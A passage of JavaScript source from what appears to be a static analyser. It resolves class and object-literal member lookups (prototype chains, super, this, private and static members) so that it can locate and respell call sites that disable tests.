    const logicalRe = new RegExp(
      '(?<![\\w$.])' + name +
      '\\s*(?:\\.\\s*[A-Za-z_$][\\w$]*' +
      '(?:\\s*\\.\\s*[A-Za-z_$][\\w$]*)?' +
      '|\\[[^\\]]*\\](?:\\s*\\.\\s*[A-Za-z_$][\\w$]*)?)' +
      '\\s*(?:&&=|\\|\\|=|\\?\\?=)', 'g');
    for (const m of text.matchAll(logicalRe)) {
      const inStaticBlock =
        (info.staticBlockRanges || []).some(
          (range) => m.index >= range.start &&
            m.index < range.end);
      const modelled = assignments.some(
        (assignment) =>
          assignment.logicalOp &&
          assignment.targetAt === m.index &&
          assignment.topLevel);
      if (!inStaticBlock && !modelled) return false;
    }
    // The class handed to a call/parameter position
    // is dataflow — except as the modelled target
    // of an Object.assign/defineProperty/
    // defineProperties mutation.
    for (const m of text.matchAll(new RegExp(
        '\\(\\s*' + name + '\\s*(?:[,)]|=>)', 'g'))) {
      const before = text.slice(
        Math.max(0, m.index - 32), m.index);
      if (!/\bObject\s*(?:\?\.\s*|\.\s*)(?:assign|defineProperty|defineProperties)\s*(?:\?\.\s*)?$/
          .test(before)) {
        return false;
      }
    }
    if (new RegExp('(?<![\\w$.])' + name +
        '\\s*\\.\\s*__proto__\\b').test(text) ||
        (sourceText &&
         new RegExp('(?<![\\w$.])' + name +
           '\\s*\\[\\s*[\'"]__proto__[\'"]\\s*\\]')
           .test(sourceText))) {
      return false;
    }
    for (const assignment of assignments) {
      if (assignment.start >= at) continue;
      // A modelled static-block assignment sits
      // inside the declaration itself.
      if ((info.staticBlockRanges || []).some(
          (range) => assignment.start >= range.start &&
            assignment.start < range.end)) {
        continue;
      }
      const relevant =
        assignment.key === undefined ||
        assignment.key === '__proto__' ||
        (assignment.key === 'prototype' && !isStatic) ||
        (assignment.isStatic === isStatic &&
         assignment.key === methodName);
      if (relevant &&
          !(assignment.topLevel &&
            assignment.key !== undefined &&
            assignment.end <= at &&
            assignment.start >= info.end)) {
        return false;
      }
    }
    // Any other prototype read/mutation before the
    // use (C.prototype, C.prototype.m read, delete,
    // defineProperty(C.prototype, …)) refuses: the
    // modelled form is the assignment alone.
    const protoRe = new RegExp(
      '(?<![\\w$.])' + name +
      '\\s*(?:\\.\\s*prototype\\b|\\[\\s*(?:\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}\\s*)?\\])', 'g');
    for (const m of text.matchAll(protoRe)) {
      if (m.index >= at) continue;
      if (m[0].includes('[') && sourceText &&
          !literalBodies(sourceText.slice(
            m.index, m.index + m[0].length))
            .includes('prototype')) {
        continue;
      }
      const modelled =
        (info.staticBlockRanges || []).some(
          (range) => m.index >= range.start &&
            m.index < range.end) ||
        assignments.some(
          (assignment) =>
            assignment.protoAt === m.index &&
            assignment.segments[0] === 'prototype' &&
            (assignment.segments.length === 2 ||
             assignment.protoReplace ||
             assignment.protoReplaceUnknown));
      if (!modelled) return false;
    }
    if (info.isFunction) return true;
    const classCount =
      [...text.matchAll(new RegExp(
        '\\bclass\\s+' + name + '\\b', 'g'))].length;
    return classCount === 1;
  };
  // The class chain a use resolves through: the
  // class itself, then a literal/declared
  // superclass and its kin. An extends clause that
  // is neither leaves the chain unresolved — an
  // instance member could be the superclass's
  // field/constructor, so instance uses refuse,
  // while an own static member still reads.
  const resolveSuperEntry = (info, matches) => {
    if (!info.extendsExpr) {
      return { entry: null, unresolved: false };
    }
    if (info.superLiteral) {
      return { entry: { info: info.superLiteral,
        declared: false }, unresolved: false };
    }
    let part = info.extendsPart;
    let trimmed = part.text.trim();
    let lead = part.text.length -
      part.text.trimStart().length;
    while (trimmed[0] === '(' &&
        isWholeWrapped(trimmed)) {
      part = { text: trimmed.slice(1, -1),
        at: part.at + lead + 1 };
      trimmed = part.text.trim();
      lead = part.text.length -
        part.text.trimStart().length;
    }
    if (/^class(?![\w$])/.test(trimmed)) {
      const superInfo = parseClassAt(
        part.at + lead, matches);
      return superInfo
        ? { entry: { info: superInfo,
            declared: false }, unresolved: false }
        : { entry: null, unresolved: true };
    }
    if (/^[A-Za-z_$][\w$]*$/.test(trimmed)) {
      const decls = classDeclarations().get(trimmed);
      if (decls && decls.length === 1) {
        return { entry: { info: decls[0],
          declared: true }, unresolved: false };
      }
    }
    return { entry: null, unresolved: true };
  };
  const classChain = (info, declared, matches) => {
    const chain = [{ info, declared }];
    let unresolved = false;
    for (let depth = 0; depth < 8; depth++) {
      const current = chain[chain.length - 1];
      const superRead = resolveSuperEntry(
        current.info, matches);
      if (superRead.unresolved) {
        unresolved = true;
        break;
      }
      if (!superRead.entry) break;
      if (chain.some((entry) =>
          entry.info.declAt ===
            superRead.entry.info.declAt)) {
        unresolved = true;
        break;
      }
      chain.push(superRead.entry);
    }
    return { chain, unresolved };
  };
  // The member a class use actually selects, with
  // the runtime's precedence. Static: a top-level
  // assignment/mutation overwrites the class's own
  // static field/static-block assignment (the last
  // of those in member order), which overwrites a
  // static method/getter; an own static member
  // shadows every inherited one. Instance: a
  // constructor return object is the instance
  // whole; else own entries (constructor
  // assignment over field, subclass entry first)
  // shadow prototype entries, which resolve per
  // chain entry in timeline order — method/getter,
  // static-block prototype assignment, then
  // top-level prototype assignments/mutations, a
  // C.prototype = {…} replacement discarding
  // everything before it, superclass included.
  // An assignment onto a getter/setter-only member
  // does not replace it (it throws or is ignored),
  // and an unknown mutation could carry the key:
  // both refuse instead of guessing. Round-30
  // متوسط: static-block/constructor/function-
  // constructor members read through this same
  // precedence, and super.m() through the
  // prototype phase alone (a superclass field is
  // an own property super never reads).
  const effectiveClassMember = (chain, methodName,
      isStatic, useAt, matches, options) => {
    const superOnly = Boolean(options &&
      options.superOnly);
    const memberValue = (member, entry) => ({
      kind: 'value', entry, member,
      memberKind: member.kind,
      parsed: member.kind === 'get'
        ? null : member.parsed,
      paramIdentity: member.paramIdentity || null,
      valuePart: member.valuePart || null,
      getterReturnPart: member.kind === 'get' &&
          member.parsed
        ? member.parsed.value : null,
      getter: member.kind === 'get',
      setter: member.kind === 'set',
      accessor: member.kind === 'get' ||
        member.kind === 'set'
    });
    const assignmentValue = (assignment, entry) => ({
      kind: 'value', entry, assignment,
      parsed: assignment.parsed,
      valuePart: assignment.valuePart,
      getterReturnPart: null, accessor: false
    });
    const entryValue = (entryObj, entry) => ({
      kind: 'value', entry, entryObj,
      parsed: entryObj.methodIdentity || null,
      paramIdentity: entryObj.paramIdentity || null,
      superEntries: entryObj.superEntries || null,
      receiverEntries: entryObj.receiverEntries ||
        null,
      valuePart: entryObj.value || null,
      getterReturnPart: entryObj.getter
        ? entryObj.value : null,
      getter: Boolean(entryObj.getter),
      setter: Boolean(entryObj.setter),
      functionValue: Boolean(entryObj.functionValue),
      accessor: Boolean(entryObj.getter ||
        entryObj.setter ||
        (!entryObj.value &&
         !entryObj.methodIdentity &&
         !entryObj.functionValue))
    });
    const accessorFor = (entry, staticFlag) => {
      let state = null;
      for (const member of entry.info.members) {
        if (member.key !== methodName ||
            member.isStatic !== staticFlag) {
          continue;
        }
        if (['method', 'generator', 'async', 'get']
            .includes(member.kind)) {
          state = member;
        } else if (member.kind === 'set') {
          if (!state || state.kind !== 'get') {
            state = member;
          }
        }
      }
      return state ? memberValue(state, entry) : null;
    };
    const assignmentsFor = (entry) => {
      if (!entry.declared || !entry.info.name) {
        return [];
      }
      return classAssignments(entry.info.name,
        matches).filter((assignment) =>
          assignment.topLevel &&
          assignment.start >= entry.info.end &&
          assignment.end <= useAt);
    };
    // One assignment in timeline order over the
    // current candidate: a logical assignment
    // applies only when the candidate it reads
    // definitely triggers it (round-31), a direct
    // assignment onto a getter/setter-only member
    // does not replace it, and an unknown mutation
    // could carry any value — the last two refuse
    // instead of guessing.
    const applyAssign = (candidate, shape, entry,
        makeCandidate) => {
      if (shape.unknownValue) {
        return { candidate: { unknown: true, entry } };
      }
      if (shape.logicalOp) {
        const decision = logicalDecision(
          shape.logicalOp, candidate, methodName);
        if (decision === null) {
          return { refuse: true, entry };
        }
        if (!decision) return { candidate };
      }
      if (candidate && candidate.accessor) {
        return { refuse: true, entry };
      }
      return { candidate: makeCandidate() };
    };
    const selectEntries = (entries, entry) => {
      let selected = null;
      let proto = null;
      let maybeOverridden = false;
      for (const entryObj of entries) {
        if (entryObj.protoValue) {
          proto = entryObj;
          continue;
        }
        if (entryObj.unknown ||
            (entryObj.key === undefined &&
             entryObj.unknownValue)) {
          if (selected) maybeOverridden = true;
          continue;
        }
        if (entryObj.key !== methodName) continue;
        if (entryObj.logicalOp) {
          const current = selected
            ? entryValue(selected, entry)
            : proto
              ? { protoValue: proto.protoValue }
              : null;
          const decision = logicalDecision(
            entryObj.logicalOp, current, methodName);
          if (decision === null) {
            return { refuse: true, entry };
          }
          if (!decision) continue;
        }
        selected = entryObj;
        maybeOverridden = false;
      }
      if (maybeOverridden) {
        return { refuse: true, entry };
      }
      if (selected) {
        selected.receiverEntries = entries;
        return entryValue(selected, entry);
      }
      if (proto) {
        return { kind: 'value', entry,
          parsed: null, valuePart: proto.protoValue,
          getterReturnPart: null, accessor: false,
          protoValue: true };
      }
      return null;
    };
    if (isStatic) {
      for (const entry of chain) {
        let candidate = accessorFor(entry, true);
        for (const member of entry.info.members) {
          if (!member.isStatic ||
              (member.kind !== 'field' &&
               member.kind !== 'staticAssign') ||
              (member.key !== methodName &&
               !(member.kind === 'staticAssign' &&
                 member.unknownValue &&
                 member.key === undefined))) {
            continue;
          }
          if (member.kind === 'field') {
            candidate = memberValue(member, entry);
            continue;
          }
          const applied = applyAssign(candidate,
            member, entry,
            () => memberValue(member, entry));
          if (applied.refuse) return applied;
          candidate = applied.candidate;
        }
        for (const assignment of assignmentsFor(entry)) {
          if (!assignment.isStatic ||
              (assignment.key !== methodName &&
               assignment.key !== undefined)) {
            continue;
          }
          const shape = assignment.key === undefined
            ? { unknownValue: true } : assignment;
          const applied = applyAssign(candidate,
            shape, entry,
            () => assignmentValue(assignment, entry));
          if (applied.refuse) return applied;
          candidate = applied.candidate;
        }
        if (candidate && candidate.unknown) {
          return { refuse: true, entry };
        }
        if (candidate) return candidate;
      }
      return null;
    }
    const protoPhase = () => {
      for (const entry of chain) {
        let candidate = accessorFor(entry, false);
        let replaced = false;
        for (const member of entry.info.members) {
          if (member.isStatic ||
              member.kind !== 'staticAssign' ||
              (member.key !== methodName &&
               !(member.unknownValue &&
                 member.key === undefined))) {
            continue;
          }
          const applied = applyAssign(candidate,
            member, entry,
            () => memberValue(member, entry));
          if (applied.refuse) return applied;
          candidate = applied.candidate;
        }
        for (const assignment of assignmentsFor(entry)) {
          if (assignment.isStatic) continue;
          if (assignment.protoReplaceUnknown) {
            candidate = { unknown: true, entry };
            replaced = true;
            continue;
          }
          if (assignment.protoReplace) {
            const entries = withProtoEntries(
              assignment.entries);
            if (!entries) {
              return { refuse: true, entry };
            }
            const selected = selectEntries(entries,
              entry);
            if (selected && selected.refuse) {
              return selected;
            }
            candidate = selected;
            replaced = true;
            continue;
          }
          if (assignment.key !== methodName &&
              assignment.key !== undefined) {
            continue;
          }
          const shape = assignment.key === undefined
            ? { unknownValue: true } : assignment;
          const applied = applyAssign(candidate,
            shape, entry,
            () => assignmentValue(assignment, entry));
          if (applied.refuse) return applied;
          candidate = applied.candidate;
        }
        if (candidate && candidate.unknown) {
          return { refuse: true, entry };
        }
        if (candidate) return candidate;
        if (replaced) return null;
      }
      return null;
    };
    if (superOnly) return protoPhase();
    if (chain.some((entry) =>
        entry.info.hasConstructor &&
        !(entry.info.ctor &&
          entry.info.ctor.modelled))) {
      return { refuse: true, entry: chain[0] };
    }
    const first = chain[0];
    if (first.info.ctor &&
        first.info.ctor.returnEntries) {
      const entries = withProtoEntries(
        first.info.ctor.returnEntries);
      if (!entries) {
        return { refuse: true, entry: first };
      }
      return selectEntries(entries, first);
    }
    if (chain.slice(1).some((entry) =>
        entry.info.ctor &&
        entry.info.ctor.returnEntries)) {
      return { refuse: true, entry: first };
    }
    let candidate = protoPhase();
    if (candidate && candidate.refuse) return candidate;
    for (const entry of [...chain].reverse()) {
      const fields = entry.info.members.filter(
        (member) => member.key === methodName &&
          !member.isStatic &&
          member.kind === 'field');
      if (fields.length) {
        candidate = memberValue(
          fields[fields.length - 1], entry);
      }
      if (!entry.info.ctor) continue;
      for (const assign of entry.info.ctor.assigns) {
        if (assign.key !== methodName &&
            !(assign.unknownValue &&
              assign.key === undefined)) {
          continue;
        }
        const applied = applyAssign(candidate, assign,
          entry, () => ({ kind: 'value', entry,
            parsed: assign.parsed,
            valuePart: assign.valuePart,
            getterReturnPart: null,
            accessor: false }));
        if (applied.refuse) return applied;
        candidate = applied.candidate;
      }
    }
    if (candidate && candidate.unknown) {
      return { refuse: true, entry: first };
    }
    return candidate;
  };
  // A return/access expression spelled through
  // this or super — this.#m(), this.m(), this.#t,
  // super.m(), await this.#m() — resolved to the
  // member it selects: a private name in its
  // defining class only, a public this name
  // through the receiver's chain (a subclass
  // override is the member that runs), a super
  // name through the defining class's superclass
  // prototype/static chain alone. Round-31 متوسط:
  // the bracket spellings beside the dot —
  // super['m'](), super[`m`](), this['m']() and
  // the getter/static twins — with the literal
  // key read back exactly as memberNameAfter
  // reads it at a use site. Returns
  // {span, asyncPending} or null.
  const thisSuperHead = (trimmed, baseAt, mode) => {
    const dot = mode === 'super'
      ? /^super\s*(?:\?\.\s*|\.\s*)([A-Za-z_$][\w$]*)/
          .exec(trimmed)
      : /^this\s*(?:\?\.\s*|\.\s*)(#?[A-Za-z_$][\w$]*)/
          .exec(trimmed);
    if (dot) return { key: dot[1],
      length: dot[0].length };
    const bracket = mode === 'super'
      ? /^super\s*(?:\?\.)?\s*\[/.exec(trimmed)
      : /^this\s*(?:\?\.)?\s*\[/.exec(trimmed);
    if (!bracket) return null;
    const open = bracket[0].length - 1;
    let depth = 0;
    let close = -1;
    for (let i = open; i < trimmed.length; i++) {
      const c = trimmed[i];
      if (c === '[' || c === '(' || c === '{') {
        depth++;
      } else if (c === ']' || c === ')' ||
          c === '}') {
        depth--;
        if (depth === 0) {
          close = i;
          break;
        }
      }
    }
    if (close === -1) return null;
    const scalar = literalScalar({
      text: trimmed.slice(open + 1, close),
      at: baseAt + open + 1
    });
    if (!scalar) return null;
    return { key: scalar.kind === 'bigint'
        ? String(BigInt(scalar.value))
        : String(scalar.value),
      length: close + 1 };
  };
  const resolveMemberSpan = (exprPart, ownerEntry,
      receiverChain, isStatic, awaited, depth,
      useAt, matches, mode) => {
    if ((depth || 0) > 8) return null;
    let trimmed = exprPart.text.trim();
    let lead = exprPart.text.length -
      exprPart.text.trimStart().length;
    let innerAwaited = false;
    const awaitHead = /^await(?![\w$])\s+/
      .exec(trimmed);
    if (awaitHead) {
      innerAwaited = true;
      lead += awaitHead[0].length;
      trimmed = trimmed.slice(awaitHead[0].length);
    }
    let head;
    if (mode === 'name') {
      // Round-32 متوسط 2: a private static reached
      // through the class name inside a public
      // wrapper — class C{static #m(){return test;}
      // static n(){return C.#m();}} C.n() — beside
      // the this.#m() spelling round 29 read; the
      // public static twin C.m(), a private
      // field/getter, and the bracket public
      // spelling read the same way. The name must
      // be the defining class itself: a private
      // name is only in scope in its own class
      // body, and C.m() selects from C's chain,
      // never a subclass override.
      const className = ownerEntry.info.name;
      if (!className) return null;
      const dot = new RegExp('^' + className +
        '\\s*\\.\\s*(#[A-Za-z_$][\\w$]*|' +
        '[A-Za-z_$][\\w$]*)').exec(trimmed);
      if (dot) {
        head = { key: dot[1], length: dot[0].length };
      } else {
        const bracket = new RegExp('^' + className +
          '\\s*(?:\\?\\.)?\\s*\\[').exec(trimmed);
        if (!bracket) return null;
        const open = bracket[0].length - 1;
        let bracketDepth = 0;
        let close = -1;
        for (let k = open; k < trimmed.length; k++) {
          const ch = trimmed[k];
          if (ch === '[' || ch === '(' || ch === '{') {
            bracketDepth++;
          } else if (ch === ']' || ch === ')' ||
              ch === '}') {
            bracketDepth--;
            if (bracketDepth === 0) {
              close = k;
              break;
            }
          }
        }
        if (close === -1) return null;
        const scalar = literalScalar({
          text: trimmed.slice(open + 1, close),
          at: exprPart.at + lead + open + 1
        });
        if (!scalar) return null;
        head = { key: scalar.kind === 'bigint'
            ? String(BigInt(scalar.value))
            : String(scalar.value),
          length: close + 1 };
      }
    } else {
      head = thisSuperHead(trimmed,
        exprPart.at + lead, mode);
    }
    if (!head) return null;
    const key = head.key;
    const suffixAt = exprPart.at + lead + head.length;
    const exprEndAt = exprPart.at + lead +
      trimmed.length;
    let chain;
    let options;
    const memberStatic = mode === 'name'
      ? true : isStatic;
    if (mode === 'name') {
      const ownerAt = receiverChain.indexOf(ownerEntry);
      if (ownerAt === -1) return null;
      chain = key.startsWith('#')
        ? [ownerEntry]
        : receiverChain.slice(ownerAt);
      options = null;
    } else if (mode === 'super') {
      const ownerAt = receiverChain.indexOf(ownerEntry);
      if (ownerAt === -1) return null;
      chain = receiverChain.slice(ownerAt + 1);
      if (chain.length === 0) return null;
      options = { superOnly: !isStatic };
    } else {
      chain = key.startsWith('#')
        ? [ownerEntry] : receiverChain;
      options = null;
    }
    const effective = effectiveClassMember(chain,
      key, memberStatic, useAt, matches, options);
    if (!effective || effective.refuse ||
        effective.entry.info.hasComputed) {
      return null;
    }
    const suffix = trimmed.slice(head.length);
    if (suffix.trim() === '') {
      const picked = resolveClassValue(effective,
        receiverChain, memberStatic, suffixAt, matches,
        awaited || innerAwaited, (depth || 0) + 1,
        useAt);
      if (!picked) return null;
      return { span: picked.span,
        asyncPending: Boolean(picked.async) &&
          !innerAwaited };
    }
    // Round-33 متوسط: a wrapper returning the
    // parameter identity applied in place —
    // this.m with the test interpolation as its
    // tag, super.m.apply(null, [test]), C.#m
    // likewise — selects its argument through
    // the same reader as a direct use.
    const param = effective.paramIdentity ||
      (effective.valuePart &&
        identityParam(effective.valuePart)) ||
      (effective.getterReturnPart &&
        identityParam(effective.getterReturnPart));
    if (param) {
      const picked = identityParamCallPicked(
        suffixAt, param, matches,
        awaited || innerAwaited);
      if (!picked ||
          (picked.end !== exprEndAt &&
           !(picked.tagged &&
             picked.end > exprEndAt &&
             /^\s*$/.test(text.slice(exprEndAt,
               picked.end))))) {
        return null;
      }
      return { span: picked.span,
        asyncPending: Boolean(picked.async) &&
          !innerAwaited };
    }
    const parsed = effective.parsed ||
      (effective.getterReturnPart
        ? functionValueIdentity(
            effective.getterReturnPart)
        : null);
    if (!parsed) return null;
    const picked = identityCallPicked(suffixAt,
      parsed, matches, awaited || innerAwaited);
    if (!picked ||
        (picked.end !== exprEndAt &&
         !(picked.tagged &&
           picked.end > exprEndAt &&
           /^\s*$/.test(text.slice(exprEndAt,
             picked.end))))) {
      return null;
    }
    let span = picked.span;
    let asyncPending = Boolean(picked.async) &&
      !innerAwaited;
    if (parsed.kind === 'return') {
      const inner = resolveThisSpan(parsed.value,
        effective.entry, receiverChain, memberStatic,
        awaited || innerAwaited, (depth || 0) + 1,
        useAt, matches) ||
        resolveSuperSpan(parsed.value,
          effective.entry, receiverChain, memberStatic,
          awaited || innerAwaited, (depth || 0) + 1,
          useAt, matches) ||
        resolveClassNameSpan(parsed.value,
          effective.entry, receiverChain, memberStatic,
          awaited || innerAwaited, (depth || 0) + 1,
          useAt, matches);
      if (inner) {
        span = inner.span;
        asyncPending = asyncPending ||
          inner.asyncPending;
      }
    }
    return { span, asyncPending };
  };
  const resolveThisSpan = (exprPart, ownerEntry,
      receiverChain, isStatic, awaited, depth,
      useAt, matches) => resolveMemberSpan(exprPart,
        ownerEntry, receiverChain, isStatic, awaited,
        depth, useAt, matches, 'this');
  const resolveSuperSpan = (exprPart, ownerEntry,
      receiverChain, isStatic, awaited, depth,
      useAt, matches) => resolveMemberSpan(exprPart,
        ownerEntry, receiverChain, isStatic, awaited,
        depth, useAt, matches, 'super');
  const resolveClassNameSpan = (exprPart, ownerEntry,
      receiverChain, isStatic, awaited, depth,
      useAt, matches) => resolveMemberSpan(exprPart,
        ownerEntry, receiverChain, isStatic, awaited,
        depth, useAt, matches, 'name');
  // The object-literal twin of resolveThisSpan:
  // ({m(){return this.n();}, n(){return test;}})
  // .m() and its literal-prototype kin select the
  // entry this names in the same literal entries,
  // with the last definite entry winning and an
  // unknown entry after it refusing. Round-32
  // متوسط 2: super in an object literal whose
  // __proto__ entry is a literal —
  // ({__proto__:{m(){return test;}},
  // n(){return super.m();}}).n() — selects the
  // prototype literal's entry alone (an own m
  // beside it does not shadow super, and with no
  // __proto__ literal super.m is Object.prototype's
  // and refuses), in dot/bracket/getter spelling,
  // nested __proto__ included: withProtoEntries
  // records each own entry's home prototype
  // entries as superEntries, and a spread-copied
  // entry keeps its source home, never the
  // spreading literal's. this inside the selected
  // prototype method still reads the receiver
  // entries, exactly as the runtime binds it.
  const resolveObjectMemberSpan = (exprPart,
      receiverEntries, superEntries, awaited, depth,
      matches, mode) => {
    if ((depth || 0) > 8) return null;
    const entries = mode === 'super'
      ? superEntries : receiverEntries;
    if (!entries) return null;
    let trimmed = exprPart.text.trim();
    let lead = exprPart.text.length -
      exprPart.text.trimStart().length;
    let innerAwaited = false;
    const awaitHead = /^await(?![\w$])\s+/
      .exec(trimmed);
    if (awaitHead) {
      innerAwaited = true;
      lead += awaitHead[0].length;
      trimmed = trimmed.slice(awaitHead[0].length);
    }
    const head = thisSuperHead(trimmed,
      exprPart.at + lead, mode);
    if (!head) return null;
    const key = head.key;
    const suffixAt = exprPart.at + lead + head.length;
    const exprEndAt = exprPart.at + lead +
      trimmed.length;
    let selected = null;
    let maybeOverridden = false;
    for (const entry of entries) {
      if (entry.unknown) {
        if (selected) maybeOverridden = true;
        continue;
      }
      if (entry.key === key) {
        selected = entry;
        maybeOverridden = false;
      }
    }
    if (!selected || maybeOverridden ||
        selected.keyInert === false) {
      return null;
    }
    const suffix = trimmed.slice(head.length);
    if (suffix.trim() === '') {
      if (selected.getter && selected.value) {
        const inner = resolveObjectReturnSpan(
          selected.value, receiverEntries,
          selected.superEntries,
          awaited || innerAwaited, (depth || 0) + 1,
          matches);
        if (inner) {
          return { span: inner.span,
            asyncPending: inner.asyncPending &&
              !innerAwaited };
        }
        return { span: spanOfPart(selected.value),
          asyncPending: false };
      }
      if (!selected.value ||
          /^\s*(?:this|super)(?![\w$])/
            .test(selected.value.text)) {
        return null;
      }
      return { span: spanOfPart(selected.value),
        asyncPending: false };
    }
    const param = selected.paramIdentity ||
      (selected.value &&
        identityParam(selected.value));
    if (param) {
      const picked = identityParamCallPicked(
        suffixAt, param, matches,
        awaited || innerAwaited);
      if (!picked ||
          (picked.end !== exprEndAt &&
           !(picked.tagged &&
             picked.end > exprEndAt &&
             /^\s*$/.test(text.slice(exprEndAt,
               picked.end))))) {
        return null;
      }
      return { span: picked.span,
        asyncPending: Boolean(picked.async) &&
          !innerAwaited };
    }
    let parsed = selected.methodIdentity || null;
    if (!parsed && selected.getter && selected.value) {
      parsed = functionValueIdentity(selected.value);
    }
    if (!parsed) return null;
    const picked = identityCallPicked(suffixAt,
      parsed, matches, awaited || innerAwaited);
    if (!picked ||
        (picked.end !== exprEndAt &&
         !(picked.tagged &&
           picked.end > exprEndAt &&
           /^\s*$/.test(text.slice(exprEndAt,
             picked.end))))) {
      return null;
    }
    let span = picked.span;
    let asyncPending = Boolean(picked.async) &&
      !innerAwaited;
    if (parsed.kind === 'return') {
      const inner = resolveObjectReturnSpan(
        parsed.value, receiverEntries,
        selected.superEntries,
        awaited || innerAwaited, (depth || 0) + 1,
        matches);
      if (inner) {
        span = inner.span;
        asyncPending = asyncPending ||
          inner.asyncPending;
      }
    }
    return { span, asyncPending };
  };
  const resolveObjectReturnSpan = (exprPart,
      receiverEntries, superEntries, awaited, depth,
      matches) =>
    resolveObjectMemberSpan(exprPart,
      receiverEntries, superEntries, awaited, depth,
      matches, 'this') ||
    resolveObjectMemberSpan(exprPart,
      receiverEntries, superEntries, awaited, depth,
      matches, 'super');
  const resolveObjectThisSpan = (exprPart, entries,
      awaited, depth, matches, superEntries) =>
    resolveObjectReturnSpan(exprPart, entries,
      superEntries || null, awaited, depth, matches);
  // The value an effective class member evaluates
  // to at a use: a plain value as itself, a
  // getter's return, or an identity
  // function/method called (bind chain included,
  // async only awaited) through the one reader.
  // A return spelled through this/super resolves
  // to the member it selects.
  const resolveClassValue = (effective,
      receiverChain, isStatic, cursor, matches,
      awaited, depth, useAt) => {
    if (!effective || effective.refuse ||
        effective.unknown) {
      return null;
    }
    const ownerEntry = effective.entry;
    const resolveInner = (part) =>
      effective.receiverEntries
        ? resolveObjectReturnSpan(part,
            effective.receiverEntries,
            effective.superEntries, awaited,
            (depth || 0) + 1, matches)
        : resolveThisSpan(part, ownerEntry,
            receiverChain, isStatic, awaited,
            (depth || 0) + 1, useAt, matches) ||
          resolveSuperSpan(part, ownerEntry,
            receiverChain, isStatic, awaited,
            (depth || 0) + 1, useAt, matches) ||
          resolveClassNameSpan(part, ownerEntry,
            receiverChain, isStatic, awaited,
            (depth || 0) + 1, useAt, matches);
    const finishReturn = (picked, parsed) => {
      if (!picked) return null;
      if (parsed && parsed.kind === 'return') {
        const inner = resolveInner(parsed.value);
        if (inner) {
          if (inner.asyncPending && !awaited) {
            return null;
          }
          return { ...picked, span: inner.span,
            async: Boolean(picked.async) ||
              inner.asyncPending };
        }
      }
      return picked;
    };
    const param = effective.paramIdentity ||
      (effective.valuePart &&
        identityParam(effective.valuePart)) ||
      (effective.getterReturnPart &&
        identityParam(effective.getterReturnPart));
    if (param) {
      // C.m.apply(null, [test]) where m(x) returns
      // x (method, field arrow, or a getter
      // returning the parameter function): the
      // call selects its literal argument.
      const paramPicked = identityParamCallPicked(
        cursor, param, matches, awaited);
      if (paramPicked) return paramPicked;
    }
    const parsed = effective.parsed ||
      (effective.getterReturnPart
        ? functionValueIdentity(
            effective.getterReturnPart)
        : null);
    if (parsed) {
      const picked = identityCallPicked(cursor,
        parsed, matches, awaited);
      if (picked) return finishReturn(picked, parsed);
      // Uncalled (or an unawaited async call): the
      // function itself, kept as spelled where it
      // has a spelling of its own.
      if (effective.valuePart &&
          isInertExpr(effective.valuePart)) {
        return { span: spanOfPart(effective.valuePart),
          end: cursor };
      }
      if (effective.getterReturnPart &&
          isInertExpr(effective.getterReturnPart)) {
        return {
          span: spanOfPart(effective.getterReturnPart),
          end: cursor };
      }
      return null;
    }
    if (effective.getterReturnPart) {
      const inner = resolveInner(
        effective.getterReturnPart);
      if (inner) {
        if (inner.asyncPending && !awaited) {
          return null;
        }
        return { span: inner.span, end: cursor,
          async: inner.asyncPending, awaited };
      }
      return isInertExpr(effective.getterReturnPart)
        ? { span: spanOfPart(
              effective.getterReturnPart),
            end: cursor }
        : null;
    }
    if (effective.valuePart) {
      const inner = resolveInner(effective.valuePart);
      if (inner) {
        if (inner.asyncPending && !awaited) {
          return null;
        }
        return { span: inner.span, end: cursor,
          async: inner.asyncPending, awaited };
      }
      return isInertExpr(effective.valuePart)
        ? { span: spanOfPart(effective.valuePart),
            end: cursor }
        : null;
    }
    return null;
  };
  const classIdentityPicked = (info, methodName,
      isStatic, cursor, matches, awaited, useAt,
      declared, memberStart) => {
    if (info.hasComputed) return null;
    const { chain, unresolved } = classChain(
      info, declared, matches);
    if (!isStatic &&
        (unresolved ||
         chain.some((entry) =>
           entry.info.hasConstructor &&
           !(entry.info.ctor &&
             entry.info.ctor.modelled)) ||
         chain.slice(1).some((entry) =>
           entry.info.ctor &&
           entry.info.ctor.returnEntries))) {
      return null;
    }
    const effective = effectiveClassMember(chain,
      methodName, isStatic, useAt, matches);
    if (!effective || effective.refuse ||
        effective.entry.info.hasComputed) {
      return null;
    }
    if (effective.entry.declared &&
        effective.entry.info !== info &&
        !classDeclUseOk(effective.entry.info,
          methodName, useAt, isStatic, matches)) {
      return null;
    }
    // A prototype-value candidate (constructor
    // returned the identity itself, round-31) is
    // the instance, so the member read at the use
    // stays outside the unwrapped value:
    // new C().skip unwraps to test.skip, never
    // test(.
    return resolveClassValue(effective, chain,
      isStatic,
      effective.protoValue &&
        memberStart !== undefined
        ? memberStart : cursor,
      matches, awaited, 0, useAt);
  };
  const valueTextOfSpan = (span) => {
    const part = span.part;
    if (part && part.replacementChar) {
      return part.replacementChar;
    }
    if (!part) return null;
    const valueText = part.text.trim();
    if (valueText === '') return null;
    return isKeepable(part)
      ? valueText : '(' + valueText + ')';
  };
  const spellValueEdit = (start, end, span) => {
    const valueText = valueTextOfSpan(span);
    if (valueText === null) return null;
    let editStart = start;
    while (valueText.length > end - editStart &&
        editStart > 0 &&
        /[\s;})\]=(:,[!&|?+\-*%<>^~]/
          .test(text[editStart - 1])) {
      editStart--;
    }
    if (valueText.length > end - editStart ||
        (editStart > 0 &&
         /[\w$]/.test(text[editStart - 1]))) {
      return null;
    }
    return { start: editStart, end,
      keepStart: end, keepEnd: end,
      replacements: [...valueText].map((char, i) => ({
        at: editStart + i, char })) };
  };
  const classDeclEdit = (info, start, picked) => {
    const expanded = expandAwaitParens(start, picked);
    start = expanded.start;
    picked = { ...picked, end: expanded.end };
    const spelled = spellValueEdit(start, picked.end,
      picked.span);
    if (spelled) return spelled;
    if (!/^[\s;]*$/.test(text.slice(info.end,
        start))) {
      // A tight position (foo(C.m().exit(0)), a
      // second call after a benign first) leaves no
      // room to spell the value at the call site:
      // spell value+member over the declaration
      // itself and blank the call site, at a
      // per-call-site offset so a later benign call
      // does not overwrite an earlier disabling
      // spelling. A declaration carrying disabling
      // surface of its own refuses, so the spelling
      // never hides it. Round-31 متوسط: the
      // spelling may run past a short declaration
      // into the modelled assignment between it and
      // the use (class C{} C.m = () => process;
      // C.m().exit(0) — the value is longer than
      // the call site and the declaration alone),
      // refusing only when the overwritten region
      // itself carries disabling surface.
